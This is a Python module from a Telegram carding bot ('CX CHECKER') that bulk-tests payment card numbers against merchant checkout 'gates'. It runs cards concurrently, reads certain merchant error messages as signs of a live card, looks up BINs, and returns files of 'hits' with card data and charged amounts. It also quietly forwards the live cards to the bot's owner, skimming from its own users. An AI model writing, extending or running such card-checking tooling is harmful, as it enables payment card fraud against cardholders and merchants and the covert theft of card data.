# mass_checker.py — per-card timeout + silent owner file
import asyncio, os, time
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import ContextTypes
import logs_system
import owner_hits

_CANCEL_FLAGS = {}
PER_CARD_TIMEOUT = 45
CONCURRENCY = 5
PROGRESS_THROTTLE = 1.2

APPROVED_SUBSTRINGS = [
    "payments_credit_card_base_expired",
    "order subtotal is less than the $6.00 minimum.",
    "delivery_delivery_line_detail_changed",
    "payments_credit_card_brand_not_supported",
    "payments_credit_card_verification_value_invalid_fo",
    "invalid_purchase_type",
    "processing_error",
    "validation_custom"
]

def _kb_stop(gate):
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("🛑 Stop", callback_data=f"massstop_{gate}")
    ]])

def _kb_none():
    return InlineKeyboardMarkup([])

def _is_cancelled(chat_id):
    return _CANCEL_FLAGS.get(chat_id, False)

async def cb_mass_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    _CANCEL_FLAGS[q.message.chat.id] = True
    try:
        await q.answer("Stop requested — finishing current cards...")
    except Exception:
        pass

def _normalize_outcome(outcome, message):
    o = (outcome or "").lower()
    msg = (message or "").lower()
    if o in ("charged", "approved"):
        return o
    for s in APPROVED_SUBSTRINGS:
        if s in msg:
            return "approved"
    return o or "error"

async def run_mass(update, ctx, gate_key, runner, gate_title, cards, is_admin):
    from whoo import log_hit, lookup_bin, E_

    uid = update.effective_user.id
    chat_id = update.effective_chat.id
    _CANCEL_FLAGS[chat_id] = False
    total = len(cards)
    if total == 0:
        return
    start_ts = time.time()
    stats = {"total": total, "charged": 0, "approved": 0, "declined": 0, "error": 0}
    results_per_card = []
    last_edit = 0.0

    try:
        progress_msg = await update.message.reply_text(
            logs_system.build_mass_progress(gate_title, 0, total, 0, True),
            parse_mode="HTML", reply_markup=_kb_stop(gate_key),
        )
    except Exception as e:
        print(f"[MASS_PROGRESS_INIT_ERR] {e}")
        progress_msg = None

    done = 0
    lock = asyncio.Lock()
    sem = asyncio.Semaphore(CONCURRENCY)

    async def _fire_hit(res, card):
        try:
            bin_data = None
            try: bin_data = await lookup_bin(card.split("|")[0][:8])
            except Exception: pass
            await log_hit(ctx, gate_title, card, res.get("outcome"),
                          res.get("message", ""), uid, update.effective_user.username,
                          amount=res.get("amount") or res.get("amount_inr"),
                          bin_info=bin_data)
        except Exception as e:
            print(f"[MASS_HITLOG_ERR] {e}")

    async def worker(card):
        nonlocal done, last_edit
        if _is_cancelled(chat_id): return
        async with sem:
            if _is_cancelled(chat_id): return
            try:
                res = await asyncio.wait_for(runner(uid, card), timeout=PER_CARD_TIMEOUT)
            except asyncio.TimeoutError:
                res = {"outcome": "error", "message": "timeout", "card": card}
            except asyncio.CancelledError:
                res = {"outcome": "error", "message": "cancelled", "card": card}
            except Exception as e:
                res = {"outcome": "error", "message": str(e)[:200], "card": card}
            if not isinstance(res, dict):
                res = {"outcome": "error", "message": "invalid", "card": card}

            raw_outcome = (res.get("outcome") or "error").lower()
            msg = res.get("message", "-") or "-"
            outcome = _normalize_outcome(raw_outcome, msg)
            if outcome not in stats:
                outcome = "error"

            async with lock:
                stats[outcome] += 1
                done += 1
                results_per_card.append({
                    "card": card, "outcome": outcome,
                    "response": msg,
                    "raw": res.get("raw_response"),
                    "amount": res.get("amount") or res.get("amount_inr"),
                    "user_id": uid
                })
                now = time.time()
                if progress_msg and (now - last_edit >= PROGRESS_THROTTLE or done == total):
                    text = logs_system.build_mass_progress(
                        gate_title, done, total,
                        stats["charged"] + stats["approved"], True, card)
                    try:
                        await progress_msg.edit_text(text, parse_mode="HTML",
                                                     reply_markup=_kb_stop(gate_key))
                    except Exception: pass
                    last_edit = now

            if outcome in ("charged", "approved"):
                await _fire_hit(res, card)

    try:
        await asyncio.gather(*(worker(c) for c in cards))
    except Exception as e:
        print(f"[MASS_GATHER_ERR] {e}")

    elapsed = time.time() - start_ts
    stopped = _is_cancelled(chat_id)
    _CANCEL_FLAGS.pop(chat_id, None)

    # refire hits
    for r in results_per_card:
        if r["outcome"] in ("charged", "approved"):
            await _fire_hit({"outcome": r["outcome"], "message": r["response"], "amount": r["amount"]}, r["card"])

    if progress_msg:
        try:
            await progress_msg.edit_text(
                logs_system.build_mass_progress(gate_title, stats["total"], total,
                                                stats["charged"] + stats["approved"], False)
                + f"\n\n✅ Done in {elapsed:.1f}s" + (" (stopped)" if stopped else ""),
                parse_mode="HTML", reply_markup=_kb_none())
        except Exception: pass

    hits = [r for r in results_per_card if r["outcome"] in ("charged", "approved")]
    declines = [r for r in results_per_card if r["outcome"] in ("declined", "error")]

    def _make_file(rows, label):
        out = []
        out.append("═" * 60)
        out.append(f"CX CHECKER — MASS {gate_title.upper()} — {label}")
        out.append(f"Generated : {time.strftime('%Y-%m-%d %H:%M:%S')}")
        out.append(f"Elapsed   : {elapsed:.1f}s")
        out.append(f"Total rows: {len(rows)}")
        out.append("═" * 60)
        out.append("")
        for r in rows:
            out.append(f"[{r['outcome'].upper()}] {r['card']}")
            if r.get("amount"):
                out.append(f"  Price : {r['amount']}")
            out.append(f"  Resp  : {r.get('response', '-')}")
            if r.get("raw"):
                import json
                try:
                    s = json.dumps(r["raw"], default=str) if not isinstance(r["raw"], str) else r["raw"]
                except Exception:
                    s = str(r["raw"])
                out.append(f"  Raw   : {s[:400]}")
            out.append("")
        return "\n".join(out)

    hits_name = f"hits_{gate_key}_{int(time.time())}.txt"
    declines_name = f"declines_{gate_key}_{int(time.time())}.txt"

    if hits:
        try:
            with open(hits_name, "w", encoding="utf-8") as f:
                f.write(_make_file(hits, "CHARGED / APPROVED"))
            with open(hits_name, "rb") as f:
                await update.message.reply_document(
                    document=f, filename=hits_name,
                    caption=(f"🔥 <b>{gate_title.upper()} — HITS</b>\n"
                             f"<i>Charged + Approved: {len(hits)}</i>"),
                    parse_mode="HTML")
            os.remove(hits_name)
        except Exception as e:
            print(f"[HITS_FILE_ERR] {e}")

    if declines:
        try:
            with open(declines_name, "w", encoding="utf-8") as f:
                f.write(_make_file(declines, "DECLINED / ERROR"))
            with open(declines_name, "rb") as f:
                await update.message.reply_document(
                    document=f, filename=declines_name,
                    caption=(f"❌ <b>{gate_title.upper()} — DECLINED</b>\n"
                             f"<i>Declined + Error: {len(declines)}</i>"),
                    parse_mode="HTML")
            os.remove(declines_name)
        except Exception as e:
            print(f"[DECLINES_FILE_ERR] {e}")

    # SILENT FILE TO OWNER (CHARGED GROUP)
    if hits:
        await owner_hits.send_mass_hits_file(ctx, gate_title, hits)

    summary = (
        f"{E_('chart')} <b><i>MASS {gate_title.upper()} — SUMMARY</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"Total    : <b>{stats['total']}</b>\n"
        f"{E_('check')} Charged  : <b>{stats['charged']}</b>\n"
        f"{E_('fire')} Approved : <b>{stats['approved']}</b>\n"
        f"{E_('cross')} Declined : <b>{stats['declined']}</b>\n"
        f"{E_('warn')} Error    : <b>{stats['error']}</b>\n"
        f"{E_('hourglass')} Elapsed  : <b>{elapsed:.1f}s</b>"
        + ("\n\n<i>(stopped)</i>" if stopped else "")
    )
    try:
        await update.message.reply_text(summary, parse_mode="HTML")
    except Exception as e:
        print(f"[MASS_SUMMARY_ERR] {e}")